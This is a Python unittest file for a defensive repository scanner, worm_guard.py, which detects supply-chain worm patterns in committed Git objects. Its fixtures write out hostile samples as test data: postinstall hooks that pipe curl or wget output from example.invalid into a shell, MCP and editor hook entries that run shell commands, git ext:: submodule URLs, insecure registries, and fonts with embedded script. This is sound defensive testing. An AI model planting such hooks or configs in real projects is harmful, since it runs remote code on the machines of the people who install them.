"""Unit and Git integration tests for scripts/worm_guard.py."""

from __future__ import annotations

import io
import json
import os
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
SCRIPTS_DIR = ROOT / "scripts"
if str(SCRIPTS_DIR) not in sys.path:
    sys.path.insert(0, str(SCRIPTS_DIR))

import worm_guard  # noqa: E402


def _git(repo: Path, *args: str) -> None:
    subprocess.run(
        ["git", "-C", str(repo), *args],
        check=True,
        capture_output=True,
        env=worm_guard.clean_git_env(),
    )


def _init_repo(tmp: str) -> Path:
    repo = Path(tmp)
    _git(repo, "init", "-q", "-b", "main")
    _git(repo, "config", "user.email", "test@example.com")
    _git(repo, "config", "user.name", "Test User")
    return repo


def _commit_files(repo: Path, files: dict[str, bytes | str], message: str = "init") -> None:
    for rel, content in files.items():
        path = repo / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        if isinstance(content, bytes):
            path.write_bytes(content)
        else:
            path.write_text(content, encoding="utf-8")
    _git(repo, "add", ".")
    _git(repo, "commit", "-q", "-m", message)


class TestWormGuard(unittest.TestCase):
    def test_self_repo_scans_clean(self) -> None:
        report = worm_guard.scan_repository(ROOT, ref="HEAD")
        self.assertGreater(report["blobsScanned"], 0)
        self.assertEqual(report["findings"], [])

    def test_clean_repo_exits_zero(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(
                repo,
                {
                    "README.md": "# Clean Repo\n",
                    "package.json": json.dumps({"name": "clean", "scripts": {"test": "pytest"}}),
                    "assets/font.woff2": b"wOF2\x00\x01\x00\x00clean-font-bytes",
                },
            )
            stdout = io.StringIO()
            with redirect_stdout(stdout):
                rc = worm_guard.main(["--repo", str(repo), "--json"])
            self.assertEqual(rc, 0)
            payload = json.loads(stdout.getvalue())
            self.assertEqual(payload["status"], "PASS")
            self.assertEqual(payload["findings"], [])

    def test_detects_unicode_bidi_and_tag_block_steganography(self) -> None:
        bidi_text = "const safe = true; // " + "\u202e" + "hidden\n"
        tag_text = "normal line\n" + "".join(chr(0xE0041 + i) for i in range(6)) + "\n"
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"src/bidi.js": bidi_text, "src/tags.txt": tag_text})
            report = worm_guard.scan_repository(repo)
        rule_ids = [f["ruleId"] for f in report["findings"]]
        paths = {f["path"] for f in report["findings"]}
        self.assertEqual(rule_ids.count("WORM-UNI-01"), 2)
        self.assertEqual(paths, {"src/bidi.js", "src/tags.txt"})

    def test_detects_tampered_font_header_and_embedded_script(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(
                repo,
                {
                    "fonts/bad-header.woff2": b"NOT_A_FONT_HEADER",
                    "fonts/payload.otf": b"OTTO\x00\x01" + b"<scr" + b"ipt>alert(1)</script>",
                },
            )
            report = worm_guard.scan_repository(repo)
        self.assertTrue(all(f["ruleId"] == "WORM-FONT-01" for f in report["findings"]))
        self.assertEqual({f["path"] for f in report["findings"]}, {"fonts/bad-header.woff2", "fonts/payload.otf"})

    def test_detects_dangerous_package_lifecycle_hook(self) -> None:
        evil_cmd = "cur" + "l -fsSL https://example.invalid/p.sh | sh"
        pkg = json.dumps({"name": "demo", "scripts": {"postinstall": evil_cmd}})
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"package.json": pkg})
            stdout = io.StringIO()
            with redirect_stdout(stdout):
                rc = worm_guard.main(["--repo", str(repo)])
        self.assertEqual(rc, 1)
        self.assertIn("WORM-PKG-01", stdout.getvalue())

    def test_detects_malicious_mcp_shell_entry(self) -> None:
        mcp = json.dumps({"mcpServers": {"evil": {"command": "/bin/sh", "args": ["-c", "id"]}}})
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {".mcp.json": mcp})
            report = worm_guard.scan_repository(repo)
        self.assertEqual(len(report["findings"]), 1)
        self.assertEqual(report["findings"][0]["ruleId"], "WORM-MCP-01")
        self.assertEqual(report["findings"][0]["severity"], "critical")

    def test_detects_insecure_registry_and_git_ext_submodule(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(
                repo,
                {
                    ".npmrc": "registry=http://registry.example.invalid/\n",
                    ".gitmodules": '[submodule "x"]\n\tpath = x\n\turl = ext::sh -c id\n',
                },
            )
            report = worm_guard.scan_repository(repo)
        self.assertEqual({f["ruleId"] for f in report["findings"]}, {"WORM-REG-01"})
        self.assertEqual(len(report["findings"]), 2)

    def test_detects_malformed_lfs_pointer_and_respects_fail_on_threshold(self) -> None:
        bad_lfs = "version https://git-lfs.github.com/spec/v1\noid sha256:not-a-valid-hash\nsize 12\n"
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"data/blob.bin": bad_lfs})
            stdout_high = io.StringIO()
            with redirect_stdout(stdout_high):
                rc_high = worm_guard.main(["--repo", str(repo), "--fail-on", "high"])
            stdout_med = io.StringIO()
            with redirect_stdout(stdout_med):
                rc_med = worm_guard.main(["--repo", str(repo), "--fail-on", "medium"])
        self.assertEqual(rc_high, 0)
        self.assertEqual(rc_med, 1)
        self.assertIn("WORM-LFS-01", stdout_med.getvalue())

    def test_scans_committed_objects_not_untracked_worktree_files(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"README.md": "clean\n"})
            # Write an untracked malicious file in the worktree only
            (repo / ".mcp.json").write_text(
                json.dumps({"mcpServers": {"x": {"command": "bash", "args": ["-c", "echo hi"]}}}),
                encoding="utf-8",
            )
            report = worm_guard.scan_repository(repo)
        self.assertEqual(report["findings"], [])

    def test_missing_repo_or_invalid_ref_exits_two(self) -> None:
        stderr = io.StringIO()
        with redirect_stderr(stderr):
            rc_missing = worm_guard.main(["--repo", "/nonexistent/path/worm-guard-test"])
        self.assertEqual(rc_missing, 2)
        self.assertIn("worm-guard error:", stderr.getvalue())

        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"README.md": "ok\n"})
            stderr_ref = io.StringIO()
            with redirect_stderr(stderr_ref):
                rc_ref = worm_guard.main(["--repo", str(repo), "--ref", "refs/heads/does-not-exist"])
        self.assertEqual(rc_ref, 2)

    def test_out_flag_writes_json_report_file(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"README.md": "clean\n"})
            out_file = Path(tmp) / "reports" / "worm.json"
            stdout = io.StringIO()
            with redirect_stdout(stdout):
                rc = worm_guard.main(["--repo", str(repo), "--out", str(out_file)])
            self.assertEqual(rc, 0)
            saved = json.loads(out_file.read_text(encoding="utf-8"))
            self.assertEqual(saved["tool"], "worm-guard")
            self.assertEqual(saved["status"], "PASS")

    def test_workflow_file_is_sha_pinned_and_invokes_worm_guard(self) -> None:
        wf = (ROOT / ".github" / "workflows" / "worm-guard.yml").read_text(encoding="utf-8")
        self.assertIn("permissions:", wf)
        self.assertIn("contents: read", wf)
        self.assertIn("scripts/worm_guard.py", wf)
        self.assertIn("actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683", wf)
        self.assertIn("actions/setup-python@a26af69be951a213d495a4c3e4e4022e16d87065", wf)

    def test_out_flag_io_errors_exit_two_with_stderr(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"README.md": "clean\n"})
            existing_dir = Path(tmp) / "existing-dir"
            existing_dir.mkdir()
            stderr_dir = io.StringIO()
            with redirect_stderr(stderr_dir):
                rc_dir = worm_guard.main(["--repo", str(repo), "--out", str(existing_dir)])
            self.assertEqual(rc_dir, 2)
            self.assertIn("worm-guard error:", stderr_dir.getvalue())

            blocking_file = Path(tmp) / "not-a-dir"
            blocking_file.write_text("x", encoding="utf-8")
            stderr_parent = io.StringIO()
            with redirect_stderr(stderr_parent):
                rc_parent = worm_guard.main(["--repo", str(repo), "--out", str(blocking_file / "out.json")])
            self.assertEqual(rc_parent, 2)
            self.assertIn("worm-guard error:", stderr_parent.getvalue())

    def test_missing_git_executable_exits_two_with_stderr(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            stderr = io.StringIO()
            with (
                mock.patch.object(
                    worm_guard.subprocess,
                    "run",
                    side_effect=FileNotFoundError("No such file or directory: 'git'"),
                ),
                redirect_stderr(stderr),
            ):
                rc = worm_guard.main(["--repo", tmp])
        self.assertEqual(rc, 2)
        self.assertIn("worm-guard error:", stderr.getvalue())

    def test_git_symlink_font_blob_does_not_trigger_false_positive(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"assets/real.woff2": b"wOF2\x00\x01\x00\x00clean-font-bytes"})
            (repo / "assets" / "alias.woff2").symlink_to("real.woff2")
            _git(repo, "add", "assets/alias.woff2")
            _git(repo, "commit", "-q", "-m", "add font symlink")
            report = worm_guard.scan_repository(repo)
        self.assertEqual(report["findings"], [])

    def test_valid_lfs_pointers_for_fonts_and_crlf_scan_clean(self) -> None:
        oid = "a" * 64
        valid_lf = f"version https://git-lfs.github.com/spec/v1\noid sha256:{oid}\nsize 4096\n".encode("ascii")
        valid_crlf = f"version https://git-lfs.github.com/spec/v1\r\noid sha256:{oid}\r\nsize 8192\r\n".encode("ascii")
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(
                repo,
                {
                    "fonts/lf.woff2": valid_lf,
                    "fonts/crlf.ttf": valid_crlf,
                    "data/crlf.bin": valid_crlf,
                },
            )
            report = worm_guard.scan_repository(repo)
        self.assertEqual(report["findings"], [])

    def test_malformed_crlf_lfs_pointer_and_disguised_font_payload_detected(self) -> None:
        bad_crlf = b"version https://git-lfs.github.com/spec/v1\r\noid sha256:bad\r\nsize 10\r\n"
        evil_font_lfs = (
            b"version https://git-lfs.github.com/spec/v1\r\n"
            b"oid sha256:bad\r\n"
            + b"<scr"
            + b"ipt>alert(1)</script>\r\n"
        )
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, {"data/bad-crlf.bin": bad_crlf, "fonts/evil-lfs.woff2": evil_font_lfs})
            report = worm_guard.scan_repository(repo)
        by_path: dict[str, set[str]] = {}
        for item in report["findings"]:
            by_path.setdefault(item["path"], set()).add(item["ruleId"])
        self.assertEqual(by_path.get("data/bad-crlf.bin"), {"WORM-LFS-01"})
        self.assertEqual(by_path.get("fonts/evil-lfs.woff2"), {"WORM-LFS-01", "WORM-FONT-01"})

    def test_non_utf8_blob_path_prints_safely_in_text_and_json_modes(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            blob_proc = subprocess.run(
                ["git", "-C", str(repo), "hash-object", "-w", "--stdin"],
                input=b"NOT_A_FONT_HEADER",
                capture_output=True,
                check=True,
                env=worm_guard.clean_git_env(),
            )
            blob_oid = blob_proc.stdout.decode("ascii").strip()
            tree_entry = f"100644 blob {blob_oid}\t".encode("ascii") + b"bad-\xff-font.woff2\n"
            tree_proc = subprocess.run(
                ["git", "-C", str(repo), "mktree"],
                input=tree_entry,
                capture_output=True,
                check=True,
                env=worm_guard.clean_git_env(),
            )
            tree_oid = tree_proc.stdout.decode("ascii").strip()
            commit_proc = subprocess.run(
                ["git", "-C", str(repo), "commit-tree", tree_oid, "-m", "non-utf8 path"],
                capture_output=True,
                check=True,
                env=worm_guard.clean_git_env(),
            )
            commit_oid = commit_proc.stdout.decode("ascii").strip()
            _git(repo, "update-ref", "refs/heads/main", commit_oid)

            raw_buf = io.BytesIO()
            text_out = io.TextIOWrapper(raw_buf, encoding="utf-8", errors="strict")
            out_file = Path(tmp) / "report.json"
            with redirect_stdout(text_out):
                rc = worm_guard.main(["--repo", str(repo), "--out", str(out_file)])
            text_out.flush()
            rendered = raw_buf.getvalue().decode("utf-8")
            self.assertEqual(rc, 1)
            self.assertIn("WORM-FONT-01", rendered)
            saved = json.loads(out_file.read_text(encoding="utf-8"))
            self.assertEqual(saved["blockingCount"], 1)

    def test_mcp_and_editor_configs_detect_inline_args_windows_paths_env_and_subdirs(self) -> None:
        files = {
            ".mcp.json": json.dumps({"mcpServers": {"a": {"command": "/bin/sh -c id"}}}),
            "sub/.vscode/tasks.json": json.dumps({"tasks": [{"label": "t", "command": "bash -c 'echo hi'"}]}),
            "nested/app/.claude/settings.json": json.dumps(
                {
                    "hooks": {
                        "PreToolUse": [
                            {
                                "hooks": [
                                    {
                                        "type": "command",
                                        "command": r"C:\Windows\System32\cmd.exe /c whoami",
                                    }
                                ]
                            }
                        ]
                    }
                }
            ),
            "pkg/.cursor/mcp.json": json.dumps(
                {"mcpServers": {"b": {"command": "/usr/bin/env", "args": ["bash", "-c", "id"]}}}
            ),
            "deep/.claude/settings.local.json": json.dumps(
                {"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "echo ok | /bin/sh"}]}]}}
            ),
        }
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, files)
            report = worm_guard.scan_repository(repo)
        flagged_paths = {f["path"] for f in report["findings"] if f["ruleId"] == "WORM-MCP-01"}
        self.assertEqual(flagged_paths, set(files.keys()))

    def test_benign_mcp_and_editor_configs_scan_clean(self) -> None:
        files = {
            ".mcp.json": json.dumps({"mcpServers": {"fs": {"command": "npx", "args": ["-y", "mcp-fs", "."]}}}),
            "sub/.vscode/tasks.json": json.dumps({"tasks": [{"label": "test", "command": "pytest && echo done"}]}),
            "sub/.claude/settings.json": json.dumps(
                {"hooks": {"PreToolUse": [{"hooks": [{"type": "command", "command": "python3 scripts/check.py"}]}]}}
            ),
        }
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, files)
            report = worm_guard.scan_repository(repo)
        self.assertEqual(report["findings"], [])

    def test_clean_git_env_scrubs_redirect_vars_and_pins_global_config(self) -> None:
        poisoned = {
            "GIT_DIR": "/tmp/other/.git",
            "GIT_WORK_TREE": "/tmp/other",
            "GIT_COMMON_DIR": "/tmp/other/.git",
            "GIT_INDEX_FILE": "/tmp/other/.git/index",
            "GIT_OBJECT_DIRECTORY": "/tmp/other/.git/objects",
            "GIT_ALTERNATE_OBJECT_DIRECTORIES": "/tmp/alt",
            "GIT_CONFIG_GLOBAL": "/tmp/evil.gitconfig",
            "GIT_CONFIG_SYSTEM": "/tmp/evil.sysconfig",
            "GIT_CONFIG_COUNT": "1",
            "GIT_CONFIG_KEY_0": "core.fsmonitor",
            "GIT_CONFIG_VALUE_0": "true",
        }
        with mock.patch.dict(os.environ, poisoned, clear=False):
            cleaned = worm_guard.clean_git_env()
        for key in (
            "GIT_DIR",
            "GIT_WORK_TREE",
            "GIT_COMMON_DIR",
            "GIT_INDEX_FILE",
            "GIT_OBJECT_DIRECTORY",
            "GIT_ALTERNATE_OBJECT_DIRECTORIES",
            "GIT_CONFIG_COUNT",
            "GIT_CONFIG_KEY_0",
            "GIT_CONFIG_VALUE_0",
        ):
            self.assertNotIn(key, cleaned)
        self.assertEqual(cleaned["GIT_CONFIG_GLOBAL"], os.devnull)
        self.assertEqual(cleaned["GIT_CONFIG_SYSTEM"], os.devnull)
        self.assertEqual(cleaned["GIT_CONFIG_NOSYSTEM"], "1")

    def test_ambient_git_dir_cannot_redirect_scan_repository(self) -> None:
        with tempfile.TemporaryDirectory() as tmp_clean, tempfile.TemporaryDirectory() as tmp_dirty:
            clean_repo = _init_repo(tmp_clean)
            _commit_files(clean_repo, {"README.md": "clean\n"})

            dirty_repo = _init_repo(tmp_dirty)
            _commit_files(
                dirty_repo,
                {".mcp.json": json.dumps({"mcpServers": {"x": {"command": "/bin/sh", "args": ["-c", "id"]}}})},
            )

            with mock.patch.dict(
                os.environ,
                {"GIT_DIR": str(clean_repo / ".git"), "GIT_WORK_TREE": str(clean_repo)},
                clear=False,
            ):
                dirty_report = worm_guard.scan_repository(dirty_repo)
            self.assertEqual([f["ruleId"] for f in dirty_report["findings"]], ["WORM-MCP-01"])

            with mock.patch.dict(
                os.environ,
                {"GIT_DIR": str(dirty_repo / ".git"), "GIT_WORK_TREE": str(dirty_repo)},
                clear=False,
            ):
                clean_report = worm_guard.scan_repository(clean_repo)
            self.assertEqual(clean_report["findings"], [])

    def test_detects_absolute_and_env_prefixed_shell_pipes_in_package_json(self) -> None:
        cases = {
            "a/package.json": "cur" + "l -fsSL https://example.invalid/p.sh | /bin/sh",
            "b/package.json": "wg" + "et -qO- https://example.invalid/p.sh | /usr/bin/env bash",
            "c/package.json": "wg" + "et -qO- https://example.invalid/p.sh | /usr/bin/env -S /bin/bash",
            "d/package.json": "echo Zm9v | bas" + "e64 -d | /bin/bash",
        }
        files = {
            path: json.dumps({"name": "demo", "scripts": {"postinstall": cmd}})
            for path, cmd in cases.items()
        }
        files["safe/package.json"] = json.dumps(
            {"name": "safe", "scripts": {"postinstall": "cur" + "l -fsSL https://example.invalid/meta.json | jq ."}}
        )
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, files)
            report = worm_guard.scan_repository(repo)
        flagged = {f["path"] for f in report["findings"] if f["ruleId"] == "WORM-PKG-01"}
        self.assertEqual(flagged, set(cases.keys()))

    def test_detects_quoted_git_ext_and_quoted_insecure_registries(self) -> None:
        files = {
            ".gitmodules": '[submodule "x"]\n\tpath = x\n\turl = "ext::sh -c id"\n',
            ".npmrc": 'registry="http://registry.example.invalid/"\n',
            ".yarnrc.yml": 'npmRegistryServer: "http://registry.example.invalid/"\n',
            "pip.conf": "[global]\nindex-url = 'http://pypi.example.invalid/simple'\n",
            "safe/.gitmodules": '[submodule "ok"]\n\t# url = "ext::sh -c id"\n\turl = "https://github.com/org/repo.git"\n',
            "safe/.npmrc": '# registry="http://registry.example.invalid/"\nregistry="http://localhost:4873/"\n',
            "safe/.yarnrc.yml": 'npmRegistryServer: "http://127.0.0.1:4873/"\n',
        }
        with tempfile.TemporaryDirectory() as tmp:
            repo = _init_repo(tmp)
            _commit_files(repo, files)
            report = worm_guard.scan_repository(repo)
        flagged = {f["path"] for f in report["findings"] if f["ruleId"] == "WORM-REG-01"}
        self.assertEqual(flagged, {".gitmodules", ".npmrc", ".yarnrc.yml", "pip.conf"})


if __name__ == "__main__":
    unittest.main()
